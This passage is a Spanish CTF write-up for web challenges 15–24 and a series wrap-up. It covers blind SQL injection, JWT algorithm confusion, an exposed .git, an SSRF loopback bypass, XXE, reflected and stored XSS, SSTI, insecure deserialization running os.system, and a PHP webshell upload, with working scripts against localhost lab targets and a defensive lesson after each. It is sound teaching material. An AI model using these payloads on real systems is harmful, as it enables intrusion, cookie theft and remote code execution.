`zzz' OR (condición) -- ` preguntamos cosas que son ciertas o falsas, y extraemos la flag de
`secretos.valor` carácter a carácter con `substr()` + `unicode()`, afinando cada byte por
búsqueda binaria (7 preguntas por carácter):

```python
import urllib.parse, urllib.request

base = "http://localhost:8015/ciega/"   # <-- cambia esto por la URL de tu despliegue

def oraculo(cond):
    u = f"zzz' OR ({cond}) -- "
    r = urllib.request.urlopen(base + "?u=" + urllib.parse.quote(u)).read().decode()
    return "Afirmativo" in r

n = None
for i in range(1, 80):
    if oraculo(f"(SELECT length(valor) FROM secretos)={i}"):
        n = i
        break
flag = ""
for i in range(1, n + 1):
    lo, hi = 32, 126
    while lo < hi:                       # búsqueda binaria del código del carácter
        mid = (lo + hi) // 2
        if oraculo(f"(SELECT unicode(substr(valor,{i},1)) FROM secretos)>{mid}"):
            lo = mid + 1
        else:
            hi = mid
    flag += chr(lo)
print(flag)
```

### Flag

```text
BitBastion{bl1nd_sql1_un_b1t_p0r_pr3gunt4}
```

> Lección: que una consulta no muestre datos no la hace segura. Mientras el comportamiento
> observable (texto, código de estado, tiempo de respuesta) dependa de la inyección, es
> explotable. La defensa sigue siendo consultas parametrizadas.
{: .prompt-warning }

---

## 16 — El pase VIP (150 pts)

> *El club emite pases de acceso firmados (JWT) y publica su clave pública para que cualquiera
> pueda verificarlos. El panel de administración solo acepta pases con rol «admin»… y a ti el
> sistema solo te entrega uno de «socio».*

**Confusión de algoritmo RS256 → HS256.** El emisor firma con RS256 (RSA, clave privada) y
publica la clave **pública** en `/jwt/clave.pem`. El verificador elige el algoritmo según la
cabecera del token: si la cambiamos a `HS256`, verificará con HMAC usando **esa misma clave
pública como secreto**… y la clave pública la tenemos. Forjamos un pase `rol=admin`:

```python
import base64, hashlib, hmac, json, urllib.request

base = "http://localhost:8016/jwt"   # <-- cambia esto por la URL de tu despliegue
def b64u(datos):
    return base64.urlsafe_b64encode(datos).rstrip(b"=").decode()

pem = urllib.request.urlopen(base + "/clave.pem").read()           # el "secreto" HMAC
hdr = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
pay = b64u(json.dumps({"usuario": "atacante", "rol": "admin"}, separators=(",", ":")).encode())
sig = b64u(hmac.new(pem, f"{hdr}.{pay}".encode(), hashlib.sha256).digest())
token = f"{hdr}.{pay}.{sig}"

req = urllib.request.Request(base + "/panel", headers={"Authorization": "Bearer " + token})
print(urllib.request.urlopen(req).read().decode())
```

### Flag

```text
BitBastion{rs256_a_hs256_c0n_l4_cl4v3_publ1c4}
```

> Lección: el servidor debe **fijar** el algoritmo esperado (`algorithms=["RS256"]`), no dejar
> que lo elija el token. Mezclar un verificador que acepta RS256 y HS256 con la misma clave es
> la vulnerabilidad clásica de las librerías JWT mal usadas.
{: .prompt-warning }

---

## 17 — Despliegue descuidado (100 pts)

> *El sitio del club se subió «a lo rápido» y quedó algo de más en el servidor. La página no
> muestra nada interesante, pero el historial del proyecto cuenta otra historia.*

**Directorio `.git/` expuesto.** Al desplegar copiando la carpeta del proyecto quedó servible
`/.git/`. Con eso se reconstruye todo el repositorio —y su historial— aunque la web no enlace a
nada. Lo rápido es `git-dumper "$URL/.git/" repo`; a mano, se recorre la cadena de
objetos `HEAD → rama → commit → árbol → blobs`:

```python
import re, urllib.request, zlib

base = "http://localhost:8017/git/.git/"   # <-- cambia esto por la URL de tu despliegue
def leer(ruta):
    return urllib.request.urlopen(base + ruta).read()

def objeto(sha):
    crudo = zlib.decompress(leer(f"objects/{sha[:2]}/{sha[2:]}"))
    _, _, cuerpo = crudo.partition(b"\x00")
    return cuerpo

ref = leer("HEAD").decode().split(": ", 1)[1].strip()
commit = objeto(leer(ref).decode().strip())
tree = objeto(re.search(rb"tree ([0-9a-f]{40})", commit).group(1).decode())
i = 0
while i < len(tree):                              # "<modo> <nombre>\x00<20 bytes sha>"
    j = tree.index(b"\x00", i)
    sha = tree[j + 1:j + 21].hex()
    i = j + 21
    m = re.search(rb"BitBastion\{[^}]+\}", objeto(sha))
    if m:
        print(m.group().decode())
```

### Flag

```text
BitBastion{f1ltr4st3_3l_d1r3ct0r10_p0r_g1t}
```

> Lección: nunca despliegues la carpeta `.git/` (ni `.env`, ni `.svn/`). El servidor debe
> bloquear esas rutas, y el despliegue debería exportar solo los archivos construidos, no el
> repositorio entero.
{: .prompt-warning }

---

## 18 — Vista previa (100 pts)

> *El club tiene un previsualizador de enlaces: le das una URL y el servidor la visita para
> mostrarte una vista previa. Bloquea las direcciones internas… ¿o solo algunas formas de
> escribirlas? Hay un panel interno escuchando en el propio servidor.*

**SSRF con bypass del filtro de loopback.** El filtro bloquea los literales `localhost` y
`127.0.0.1`, pero la IP de loopback admite muchas representaciones: decimal `2130706433`, hex
`0x7f000001`, forma corta `127.1` o IPv6 `::1`. Ninguna coincide con el literal prohibido, y
todas apuntan al mismo sitio. Alcanzamos el panel interno:

```bash
curl -s "$URL/fetch?url=http://2130706433/"   # 2130706433 == 127.0.0.1
```

### Flag

```text
BitBastion{ssrf_byp4ss_c0n_1p_d3c1m4l_0_h3x}
```

> Lección: las listas negras de SSRF se esquivan siempre. Hay que resolver el host a IP y
> **rechazar** rangos privados/loopback (`127.0.0.0/8`, `10/8`, `169.254/16`, `::1`), validar
> tras la resolución DNS y, si se puede, salir por un proxy sin acceso a la red interna.
{: .prompt-warning }

---

## 19 — Ficha de socio (150 pts)

> *El club importa fichas de socios en formato XML. El procesador es «completo»: admite
> definiciones de tipo (DOCTYPE) y entidades. Quizá puedas hacer que lea algo que no debería.*

**XXE (XML External Entity).** El parser procesa `DOCTYPE` y entidades externas. Declaramos una
entidad que apunta a un archivo del servidor con `file://` y la referenciamos dentro de un
campo que luego se refleja en la respuesta:

```bash
curl -s "$URL/import" -H "Content-Type: application/xml" --data-binary @- <<'XML'
<?xml version="1.0"?>
<!DOCTYPE socio [ <!ENTITY xxe SYSTEM "file:///etc/club/flag.txt"> ]>
<socio><nombre>&xxe;</nombre><rol>recluta</rol></socio>
XML
```

El contenido de `/etc/club/flag.txt` sale donde el servidor esperaba el `<nombre>`.

### Flag

```text
BitBastion{xxe_l33_4rch1v0s_c0n_3nt1d4d3s_3xt3rn4s}
```

> Lección: deshabilita el procesamiento de DTD y entidades externas en el parser
> (`resolve_entities=False`, `no_network`, `defusedxml`). XXE permite leer archivos, SSRF e
> incluso DoS (*billion laughs*).
{: .prompt-warning }

---

## 20 — Buscador curioso (100 pts)

> *El buscador del club te muestra lo que escribiste… tal cual. Hay un administrador que abre
> los enlaces que le reportas, y su sesión vale oro. Un filtro intenta frenar los scripts, pero
> no mira más que una cosa.*

**XSS reflejado con bypass de filtro.** El parámetro `?q` se refleja sin escapar. El filtro
solo borra la cadena `<script>` **en minúsculas**: no cubre otras etiquetas ni los manejadores
de evento. Un `<img onerror=…>` ejecuta igual. Luego se reporta el enlace al admin, que lo abre
con su sesión:

```text
payload:  <img src=x onerror=alert(document.cookie)>
```

```bash
# el admin visita la URL que le reportamos y su cookie se filtra
curl -s "$URL/reportar?url=$URL/%3Fq%3D%3Cimg%20src%3Dx%20onerror%3Dalert(document.cookie)%3E"
```

### Flag

```text
BitBastion{xss_r3fl3j4d0_byp4ss_d3l_f1ltr0}
```

> Lección: las listas negras de XSS («borra `<script>`») nunca son completas. La defensa es
> **escapar según el contexto** de salida (HTML, atributo, JS) y una `Content-Security-Policy`
> que impida ejecutar scripts en línea.
{: .prompt-warning }

---

## 21 — Libro de visitas (100 pts)

> *Deja un mensaje en el muro del club. El administrador revisa el muro de vez en cuando con su
> sesión abierta… y los comentarios se muestran tal cual se escriben.*

**XSS almacenado.** Los comentarios se guardan y se renderizan **sin escapar**, así que el
vector queda plantado en la página para todo el que la visite. Publicamos el comentario
malicioso y, cuando el admin revisa el muro, su cookie se filtra:

```bash
curl -s "$URL/" --data-urlencode 'comentario=<img src=x onerror=alert(document.cookie)>'
curl -s "$URL/revisar"    # simula al admin abriendo el muro
```

### Flag

```text
BitBastion{xss_4lm4c3n4d0_r0b4_l4_c00k13_d3l_4dm1n}
```

> Lección: el XSS almacenado es peor que el reflejado porque no necesita engañar a la víctima
> con un enlace: basta que visite una página normal. Escapa siempre al renderizar contenido de
> usuario y marca las cookies de sesión como `HttpOnly`.
{: .prompt-warning }

---

## 22 — Tarjeta de bienvenida (150 pts)

> *El club te genera una tarjeta de bienvenida personalizada con tu nombre. El generador es más
> listo de lo que parece: evalúa pequeñas expresiones. A ver qué más sabe hacer.*

**SSTI (Server-Side Template Injection).** El `nombre` se incrusta **dentro** de la plantilla y
luego se evalúan las expresiones {% raw %}`{{ … }}`{% endraw %}. Se confirma con {% raw %}`{{ 7*7 }}`{% endraw %} → `49` (si saliera el
texto tal cual en lugar de `49`, no habría SSTI; aquí se evalúa). El contexto expone un objeto `config`, y la flag está
en `config.FLAG`:

```bash
curl -s "$URL/?nombre=%7B%7B%207*7%20%7D%7D"        # comprobación: 49
curl -s "$URL/?nombre=%7B%7B%20config.FLAG%20%7D%7D"
```

### Flag

```text
BitBastion{sst1_3n_l4_pl4nt1ll4_d3_b13nv3n1d4}
```

> Lección: nunca metas entrada del usuario en el **código fuente** de la plantilla. Pásala como
> **dato** a un `render` con contexto acotado; en motores reales (Jinja2) el SSTI escala a RCE a
> través de los atributos internos de los objetos.
{: .prompt-warning }

---

## 23 — Preferencias (150 pts)

> *El portal recuerda tus preferencias (tema, color) en una cookie. Para «recordarlas», el
> servidor deserializa esa cookie al estilo de pickle… confiando en lo que venga dentro.*

**Deserialización insegura.** La cookie `prefs` es `base64(JSON)`, y al deserializar el
servidor respeta una directiva `__reduce__`: si el objeto la trae, «reconstruye» llamando a la
función indicada con sus argumentos — el mismo mecanismo que hace peligroso a `pickle`.
Forjamos una cookie que ejecute un comando:

```python
import base64
import json
import urllib.request

url = "http://localhost:8023/serial"   # <-- cambia esto por la URL de tu despliegue

# La directiva __reduce__ pide llamar a os.system con el comando como argumento.
prefs = {"__reduce__": ["os.system", "cat /flag.txt"]}
cookie = base64.urlsafe_b64encode(json.dumps(prefs).encode()).decode().rstrip("=")

peticion = urllib.request.Request(url + "/", headers={"Cookie": "prefs=" + cookie})
print(urllib.request.urlopen(peticion).read().decode())
```

### Flag

```text
BitBastion{d3s3r14l1z4c10n_1ns3gur4_c0n_r3duc3}
```

> Lección: no deserialices datos controlados por el usuario con formatos que ejecutan código
> (`pickle`, o este `__reduce__` imitado). Usa JSON «plano» hacia estructuras conocidas y firma
> las cookies (HMAC) para que no se puedan alterar.
{: .prompt-warning }

---

## 24 — Foto de perfil (100 pts)

> *Sube tu foto de perfil al club. Solo se aceptan imágenes, claro… pero el guardia de la puerta
> solo mira el final del nombre del archivo.*

**Subida con doble extensión.** La validación solo comprueba que el nombre **termine** en una
extensión de imagen. Un `shell.php.png` pasa el filtro (acaba en `.png`) pero el servidor lo
sirve/ejecuta como PHP por contener `.php`. Subimos una webshell y la invocamos:

```bash
# shell.php.png  ->  <?php system($_GET["c"]); ?>
curl -s "$URL/" -F 'archivo=@shell.php.png;type=image/png'
curl -s "$URL/archivos/shell.php.png?c=cat%20/flag.txt"
```

### Flag

```text
BitBastion{sub1d4_c0n_d0bl3_3xt3ns10n_php}
```

> Lección: valida el **tipo real** del archivo (magic bytes), no la extensión; renombra con un
> nombre generado y una extensión segura; y guarda las subidas en un directorio **sin permiso
> de ejecución**, servido como contenido estático inerte.
{: .prompt-warning }

---

## Cierre de la categoría (y de la serie)

La categoría Web resume casi todo el OWASP Top 10 en miniatura:

- **Inspector / Robots** — no existe el "secreto" en el cliente.
- **Galletas / Pase digital** — estado de sesión sin firmar o con `alg:none`.
- **Login** — SQL injection.
- **BitNotas** — IDOR (autorización por objeto).
- **Solo socios** — confiar en cabeceras que pone el cliente.
- **BitTienda** — validar solo en el navegador.
- **Documentos** — path traversal y filtros ingenuos.
- **Diagnóstico de red** — inyección de comandos.
- **Salida segura** — open redirect por mirar una subcadena en vez del host.
- **Tu perfil** — asignación masiva: campos que el formulario no mostraba.
- **Acceso del club** — inyección NoSQL con operadores (`$ne`).
- **¿Eres socio?** — SQLi a ciegas: un bit de información por pregunta.
- **El pase VIP** — confusión de algoritmo JWT (RS256 → HS256).
- **Despliegue descuidado** — `.git/` servido: el repositorio entero, al aire.
- **Vista previa** — SSRF esquivando un filtro de loopback por notación.
- **Ficha de socio** — XXE: entidades externas que leen archivos del servidor.
- **Buscador curioso / Libro de visitas** — XSS reflejado y almacenado.
- **Tarjeta de bienvenida** — SSTI en un motor de plantillas.
- **Preferencias** — deserialización insegura (`__reduce__`).
- **Foto de perfil** — subida con doble extensión.
- **La Fortaleza** — cómo se ve un ataque **real**: no una bala de plata, sino una cadena de
  fallos pequeños donde la salida de cada uno es la entrada del siguiente.

El mensaje de fondo de todo el CTF: la seguridad se rompe por la **suma** de descuidos. Un
filtro que casi funciona, un hash un poco débil, una comprobación que falta. Cada muralla de
La Fortaleza era, por separado, un error "menor". Juntas, son 300 puntos.

Con esto cierro los writeups del **CTF de BitBastion** (los de las otras categorías están en
[la categoría BitBastion](/categories/bitbastion/)).
Gracias a todos los que jugaron. 🏰
